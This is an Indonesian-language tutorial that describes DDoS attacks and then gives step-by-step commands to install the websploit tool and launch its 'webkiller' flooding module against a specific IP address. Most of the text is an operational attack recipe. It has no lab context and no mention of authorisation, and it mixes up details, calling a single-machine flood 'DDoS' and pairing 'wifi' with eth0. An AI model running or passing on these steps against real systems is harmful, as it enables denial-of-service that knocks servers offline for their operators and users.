DDoS biasa dilakukan dengan menggunakan beberapa sistem komputer yang digunakan sebagai sumber serangan. Jadi mereka melakukan serangan ke satu server melalui beberapa komputer agar jumlah traffic juga bisa lebih tinggi. Serangan DDoS bisa dibilang seperti kemacetan lalu lintas yang menghalangi pengemudi untuk mencapai tujuan yang diinginkan dengan tepat waktu.

salah satu tools yang digunakan oleh saya adalah menggunakan websploit yang ada pada kali Linux
berikut langkah-langkahnya

1. install websploit dengan 
`git clone https://github.com/The404Hacking/websploit.git`
`cd websploit`
`chmod 777 *.py`
`python2 websploit.py`


2. kemudian buka modul yang tersedia dengan
`show modules`

3. pilih network/webkiller dengan perintah

`use network/webkiller`

4. kemudian buka options yang dibutuhkan dengan perintah 

`show options`
5. kemudian masukan target dengan `set TARGET 139.180.219.239` kemudian jika menggunakan jaringan wifi `set Interface eth0`

6. jika proses sedang berlangsung, cek log pada target maka proses DDOS berlangsung